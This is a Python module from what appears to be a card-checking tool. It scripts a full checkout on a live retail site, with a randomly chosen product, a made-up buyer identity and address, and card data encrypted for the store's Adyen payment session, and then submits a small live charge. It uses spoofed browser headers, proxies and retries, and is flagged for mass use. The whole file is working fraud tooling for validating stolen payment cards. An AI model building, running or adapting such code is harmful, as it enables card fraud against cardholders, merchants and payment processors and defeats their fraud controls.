import asyncio
import json
import random
import time
import uuid

from app.core import result as R
from app.gates import gate
from app.gates.adyen.jwe import encrypt_card
from app.gates.adyen.riskdata import RISK_CLIENT_DATA
from app.gates.adyen_reasons import settle
from app.transport.http import CLIENT

BASE = "https://www.hollandandbarrett.com"
API = BASE + "/v1/apigw"
ADYEN = "https://checkoutshopper-live.adyen.com/checkoutshopper/v1/sessions"

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
)

PRODUCTS = (
    "068992",
    "61000021",
    "61000039",
    "61000043",
    "61000052",
    "61000058",
    "61000059",
    "61000065",
    "61000086",
    "61000113",
    "61000114",
    "61000246",
    "61000248",
    "61000255",
    "61000287",
    "61001478",
    "61001484",
)

PRODUCT_PATH = "/shop/product/panda-all-natural-soft-liquorice-%s"
TOTAL = "4.15"

FIRST = "Xy"
LAST = "Ab"
POSTAL = "SW1 1AA"
COUNTRY = "GBR"

_mark = 0


def _identity():
    global _mark
    _mark = (_mark + 1) % 100000
    token = uuid.uuid4().hex
    return {
        "first": FIRST + token[:6],
        "last": LAST + token[6:11],
        "phone": str(7200000000 + random.randint(0, 99999999)),
        "email": "d" + str(random.randint(100000, 999999)) + "@indigobook.com",
        "city": "Lon" + token[12:17],
        "street": token[18:28],
    }

_BASE_HEADERS = {
    "accept": "*/*",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "pragma": "no-cache",
    "priority": "u=1, i",
    "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    "user-agent": UA,
    "origin": BASE,
}

_BROWSER = {
    "acceptHeader": "*/*",
    "colorDepth": 24,
    "language": "en-US",
    "javaEnabled": False,
    "screenHeight": 864,
    "screenWidth": 1536,
    "userAgent": UA,
    "timeZoneOffset": -330,
}


def _stamp_ms():
    return int(time.time() * 1000)


def _hex64():
    return uuid.uuid4().hex.upper() + uuid.uuid4().hex.upper()


def _jar(jar, extra=None):
    parts = [f"{k}={v}" for k, v in jar.items()]
    if extra:
        parts.extend(extra)
    return "; ".join(parts)


def _merge(jar, resp):
    raw = resp.headers.get("set-cookie")
    if not raw:
        return
    for chunk in str(raw).split(","):
        pair = chunk.split(";", 1)[0].strip()
        if "=" in pair:
            key, _, value = pair.partition("=")
            key = key.strip()
            if key:
                jar[key] = value.strip()


async def _post(url, jar, referer, body, extra=None, proxy=None):
    headers = dict(_BASE_HEADERS)
    headers["content-type"] = "application/json"
    headers["referer"] = referer
    if jar:
        headers["cookie"] = _jar(jar)
    if extra:
        headers.update(extra)
    resp = await CLIENT.request(
        "POST", url, headers=headers, data=json.dumps(body), proxy=proxy
    )
    _merge(jar, resp)
    return resp


@gate("adyen-4-15", "Adyen $4.15", category="charge", price="4.15", mass=True, timeout=120.0)
async def adyen_4_15(req):
    result = R.GATEWAY_UNAVAILABLE
    for attempt in range(4):
        result = await _attempt(req)
        if not isinstance(result, dict) and result not in (
            R.GATEWAY_UNAVAILABLE,
            R.PROCESSING_ERROR,
            R.TIMEOUT,
            R.UNKNOWN_DECLINE,
        ):
            return result
        await asyncio.sleep(2.0 + attempt * 2.5)
    return result


async def _attempt(req):
    card = req.card
    jar = {}
    proxy = req.proxy.url if req.proxy else None
    product = random.choice(PRODUCTS)
    who = _identity()
    referer = BASE + (PRODUCT_PATH % product)

    resp = await _post(
        API + "/v4/update-basket-detail",
        jar,
        referer,
        {"input": {"incrementQuantity": True, "items": [{"id": product, "quantity": 1}]}},
        proxy=proxy,
    )
    if resp.status >= 400:
        return R.GATEWAY_UNAVAILABLE
    try:
        basket_id = json.loads(resp.text)["body"]["basket"]["id"]
    except Exception:
        return R.GATEWAY_UNAVAILABLE
    jar["bid"] = basket_id

    referer = BASE + "/checkout"
    resp = await _post(
        API + "/v2/checkout/customer-identity/add",
        jar,
        referer,
        {
            "input": {
                "basketId": basket_id,
                "firstName": who["first"],
                "lastName": who["last"],
                "phoneNumber": who["phone"],
                "email": who["email"],
                "emailMarketingConsent": False,
            }
        },
        proxy=proxy,
    )
    if resp.status >= 400:
        return R.GATEWAY_UNAVAILABLE
    try:
        checkout_id = json.loads(resp.text)["body"]["add_customer_identity"]["id"]
    except Exception:
        return R.GATEWAY_UNAVAILABLE

    resp = await _post(
        API + "/v2/checkout/delivery-information/add",
        jar,
        referer,
        {
            "input": {
                "checkoutId": checkout_id,
                "address": {
                    "city": who["city"],
                    "state": "",
                    "country": COUNTRY,
                    "postalCode": POSTAL,
                    "addressLine1": who["street"],
                    "addressLine2": "",
                    "addressLine3": "",
                },
                "contact": {
                    "title": "",
                    "lastName": who["last"],
                    "firstName": who["first"],
                    "phoneNumber": who["phone"],
                },
            }
        },
        proxy=proxy,
    )
    if resp.status >= 400:
        return R.GATEWAY_UNAVAILABLE

    await asyncio.sleep(0.5)
    resp = await _post(
        API + "/payments/setup/",
        jar,
        referer,
        {},
        {"x-hbi-frontend-total": TOTAL, "x-hbi-payment-method": "scheme"},
        proxy=proxy,
    )
    if resp.status >= 400:
        return R.GATEWAY_UNAVAILABLE
    try:
        setup = json.loads(resp.text)["body"]["paymentSetup"]
        if not setup:
            return R.GATEWAY_UNAVAILABLE
        client_key = setup["clientKey"]
        session_id = setup["id"]
        session_data = setup["sessionData"]
    except Exception:
        return R.GATEWAY_UNAVAILABLE

    sealed = await encrypt_card(client_key, BASE, referer, card.number, card.month, card.year)
    if sealed is None:
        return R.GATEWAY_UNAVAILABLE

    payload = {
        "sessionData": session_data,
        "riskData": {"clientData": RISK_CLIENT_DATA},
        "paymentMethod": {
            "type": "scheme",
            "holderName": "",
            **sealed,
            "brand": card.brand,
            "checkoutAttemptId": f"{uuid.uuid4()}{_stamp_ms()}{_hex64()}",
        },
        "browserInfo": _BROWSER,
        "clientStateDataIndicator": True,
    }
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "content-type": "application/json",
        "origin": BASE,
        "pragma": "no-cache",
        "priority": "u=1, i",
        "referer": referer,
        "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": UA,
    }
    resp = await CLIENT.request(
        "POST",
        f"{ADYEN}/{session_id}/payments?clientKey={client_key}",
        headers=headers,
        json=payload,
        proxy=proxy,
    )
    if resp.status != 200:
        return R.GATEWAY_UNAVAILABLE
    try:
        body = json.loads(resp.text)
    except Exception:
        return R.GATEWAY_UNAVAILABLE
    return settle(body)
